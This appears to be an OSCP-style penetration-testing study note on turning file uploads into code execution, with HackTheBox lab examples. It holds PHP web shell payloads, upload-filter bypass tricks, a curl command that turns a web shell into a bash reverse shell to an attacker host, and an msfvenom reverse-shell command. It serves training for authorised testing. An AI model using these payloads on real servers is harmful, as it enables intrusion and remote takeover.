---
title: File upload and execution chains
description: Analyze upload processing and turn a trusted file workflow into a controlled
  execution test
tags:
  - oscp
  - techniques
  - web
  - file-upload
  - execution
  - initial-access
---

# File upload and execution chains

## The important question

An upload is not automatically code execution. Identify who processes the file, where it is stored, what parser opens it, what identity performs the action, and whether the resulting behavior is observable.

## Workflow

1. Capture the complete upload request and identify validation on extension, MIME type, archive contents, filename, and size.
2. Determine whether the file is stored, unpacked, previewed, indexed, or opened by another process.
3. Identify the processing identity and trigger: immediate request, scheduled task, login, admin review, desktop shell, or service poll.
4. Build the least dangerous proof first: a controlled file read, DNS/SMB callback, or benign command that proves the parser/identity.
5. Match the payload architecture and callback route to the target. Record delivery, trigger, listener, and resulting identity separately.
6. Save the original file and exact package structure; document cleanup and scope.

## Bypassing upload validation

```text
# Extension tricks when .php is blocked (PHP handlers)
shell.phtml  shell.php3  shell.php4  shell.php5  shell.php7  shell.pht  shell.phar
shell.pHp    shell.php.  shell.php%00.jpg    shell.php.jpg    shell.jpg.php

# Content-Type / MIME: change the header in Burp
Content-Type: image/png     (while the body is PHP)

# Magic bytes: prepend a real signature so a content check passes
GIF89a;<?php system($_GET['c']); ?>        # GIF header + PHP
# PNG \x89PNG\r\n, JPEG \xFF\xD8\xFF — put the tag after the header

# Polyglot via EXIF comment (served by a .php that includes it)
exiftool -Comment='<?php system($_GET["c"]); ?>' image.jpg

# Apache override when only images are allowed and you can upload .htaccess
# .htaccess:  AddType application/x-httpd-php .jpg
```

A web shell body and ASPX/JSP variants are in the [[OSCP/Reference/Shells#Web Shells (PHP)|shells reference]]; PHP filter-bypass extensions are listed in the [[OSCP/Reference/Web#PHP Upload Filter Bypasses|web reference]].

```bash
# After upload, drive the web shell straight to a reverse shell
curl "http://<RHOST>/uploads/shell.php?c=bash+-c+'bash+-i+>%26+/dev/tcp/<LHOST>/<LPORT>+0>%261'"
```

## Bypassing client-side validation

Many apps validate the file only in front-end JavaScript (an `accept=".jpg,.png"` input, or an `onchange="checkFile(this)"` handler). The check never reaches the server, so bypass it:

- Intercept the upload in Burp and change `filename=` (and `Content-Type`, if checked) to your payload after the browser's own check has passed.
- Or disable the check in the browser: open the page inspector, drop the `onchange`/`accept` attributes, or redefine the validation function in the console.

Confirm the real back-end language first so the web shell matches it (`.php`, `.aspx`, `.jsp`): read response headers, visible extensions, or Wappalyzer, then probe `index.php` / `index.aspx` / etc.

```bash
msfvenom -p php/reverse_php LHOST=<LHOST> LPORT=<LPORT> -f raw > reverse.php   # quick PHP reverse shell to upload
```

## Reusable patterns

| Pattern                                               | Prerequisites to prove                                                                                    |
|-------------------------------------------------------|-----------------------------------------------------------------------------------------------------------|
| Archive or document causes an outbound authentication | The backend opens the file and can reach the attacker over the chosen protocol                            |
| Extension/package is trusted by a loader              | Write access to the consumed location, accepted manifest, and a trigger that runs under a useful identity |
| Upload reaches an executable web directory            | Server-side execution is enabled and the uploaded path is predictable                                     |
| Application input reaches a command or template       | The vulnerable feature is reachable and the controlled output can be observed                             |

## HTB examples

- [[Writeups/HTB-Machines/NanoCorp-Writeup|NanoCorp]]: a `.library-ms` file inside a ZIP caused Windows Explorer to authenticate to Responder as `web_svc`; the upload was a credential-capture primitive, not a shell by itself.
- [[Writeups/HTB-Machines/Checkpoint-Writeup|Checkpoint]]: a writable `DevDrop` share accepted a malicious `.vsix`; VS Code loaded its activation code as `ryan.brooks`.
- [[Writeups/HTB-Machines/MonitorsFour-Writeup|MonitorsFour]]: authenticated Cacti input reached `rrdtool`, which was used to write a webshell and then fetch a reverse shell.
- [[Writeups/HTB-Machines/Logging-Writeup|Logging]]: a writable staging directory and a scheduled task created a DLL search/load hijack as `jaylee.clifton`.
- [[Writeups/HTB-Machines/Chemistry|Chemistry]]: a CIF upload reached a vulnerable parser (`searchsploit cif` → Pymatgen arbitrary code execution) — the upload was the delivery, a known parser bug was the sink. See [[OSCP/03-Initial-Access/Service-Exploitation|service exploitation]].
- [[Writeups/HTB-Machines/Alert|Alert]]: a markdown-viewer upload was constrained to `.md`; the win came from how the file was then processed, not a raw webshell.

## Evidence checklist

- [ ] Original request and response saved.
- [ ] Validation bypass, if any, recorded.
- [ ] Storage path and processing identity confirmed.
- [ ] Trigger and callback route confirmed.
- [ ] Resulting identity verified with `id`, `whoami`, hostname, or equivalent.
